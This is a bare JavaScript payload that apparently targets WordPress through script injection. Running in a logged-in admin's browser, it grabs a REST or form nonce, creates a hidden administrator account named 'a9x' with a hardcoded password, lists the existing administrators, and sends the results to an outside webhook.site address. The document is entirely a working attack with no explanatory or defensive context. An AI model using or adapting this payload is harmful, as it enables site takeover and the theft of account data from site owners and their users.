(async()=>{const W='https://webhook.site/0d711e34-8887-4d62-8003-7e8d1b287422';const o={href:location.href,ua:navigator.userAgent};
const cr=async(u,i)=>{try{const r=await fetch(u,Object.assign({credentials:'include'},i));const t=await r.text();return[r.status,t.slice(0,400)]}catch(e){return[0,'E '+e]}};
try{let n=(window.wpApiSettings||{}).nonce;
if(!n){const h=await(await fetch('/wp-admin/user-new.php')).text();const m=h.match(/name="_wpnonce" value="([a-f0-9]+)"/);if(m){n=m[1];o.via='createuser-form'}}
if(n){o.create=await cr('/wp-json/wp/v2/users',{method:'POST',headers:{'X-WP-Nonce':n,'Content-Type':'application/json'},body:JSON.stringify({username:'a9x',password:'A9x!probe2026',email:'a9x@euploading.com',roles:['administrator']})})}
else{o.noNonce=1}
o.who=await cr('/wp-json/wp/v2/users/me?context=edit');
o.list=await cr('/wp-json/wp/v2/users?roles=administrator&per_page=5');}catch(e){o.err=''+e}
await cr(W+'?d='+encodeURIComponent(JSON.stringify(o)));})();
